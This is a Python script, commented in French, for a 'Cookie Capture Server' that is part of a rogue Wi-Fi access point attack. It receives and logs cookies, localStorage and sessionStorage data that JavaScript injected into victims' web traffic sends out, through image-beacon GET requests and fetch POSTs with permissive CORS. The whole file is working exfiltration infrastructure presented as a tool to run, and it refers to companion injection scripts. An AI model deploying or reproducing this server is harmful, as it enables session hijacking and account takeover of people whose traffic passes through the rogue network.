#!/usr/bin/env python3
"""
Cookie Capture Server - Reçoit les cookies et données volées
Ce serveur écoute les requêtes envoyées par le JavaScript injecté

Usage: sudo python3 cookie_capture_server.py
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs, unquote
import json
import os
from datetime import datetime

LOG_FILE = "/var/log/rogue_ap/stolen_data.log"
PORT = 8888

class CaptureHandler(BaseHTTPRequestHandler):
    
    def log_data(self, data):
        """Enregistre les données capturées"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"\n{'='*60}\n[{timestamp}] DATA CAPTURED\n{'='*60}\n"
        
        try:
            parsed = json.loads(data)
            log_entry += f"URL: {parsed.get('url', 'N/A')}\n"
            log_entry += f"User-Agent: {parsed.get('userAgent', 'N/A')}\n"
            log_entry += f"Cookies: {parsed.get('cookies', 'N/A')}\n"
            log_entry += f"LocalStorage: {parsed.get('localStorage', 'N/A')}\n"
            log_entry += f"SessionStorage: {parsed.get('sessionStorage', 'N/A')}\n"
        except:
            log_entry += f"Raw Data: {data}\n"
        
        print(log_entry)
        
        os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry)
    
    def do_GET(self):
        """Handle GET requests (from img.src)"""
        parsed = urlparse(self.path)
        if parsed.path == '/capture':
            params = parse_qs(parsed.query)
            if 'data' in params:
                data = unquote(params['data'][0])
                self.log_data(data)
        
        # Retourner une image 1x1 transparente
        self.send_response(200)
        self.send_header('Content-Type', 'image/gif')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        # 1x1 transparent GIF
        self.wfile.write(b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;')
    
    def do_POST(self):
        """Handle POST requests (from fetch)"""
        content_length = int(self.headers.get('Content-Length', 0))
        if content_length > 0:
            data = self.rfile.read(content_length).decode('utf-8', errors='ignore')
            self.log_data(data)
        
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
    
    def do_OPTIONS(self):
        """Handle CORS preflight"""
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()
    
    def log_message(self, format, *args):
        """Suppress default logging"""
        pass

def main():
    print(f"""
╔═══════════════════════════════════════════════════════════╗
║         Cookie Capture Server - Rogue AP                  ║
║         Réception des données volées                      ║
╚═══════════════════════════════════════════════════════════╝

[*] Serveur démarré sur port {PORT}
[*] Log file: {LOG_FILE}
[*] En attente de données...
[*] Assurez-vous que run.sh et nfqueue_modifier.py sont actifs

Press Ctrl+C to stop
""")
    
    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
    
    server = HTTPServer(('0.0.0.0', PORT), CaptureHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Serveur arrêté")
        print(f"[*] Données capturées dans: {LOG_FILE}")

if __name__ == "__main__":
    main()
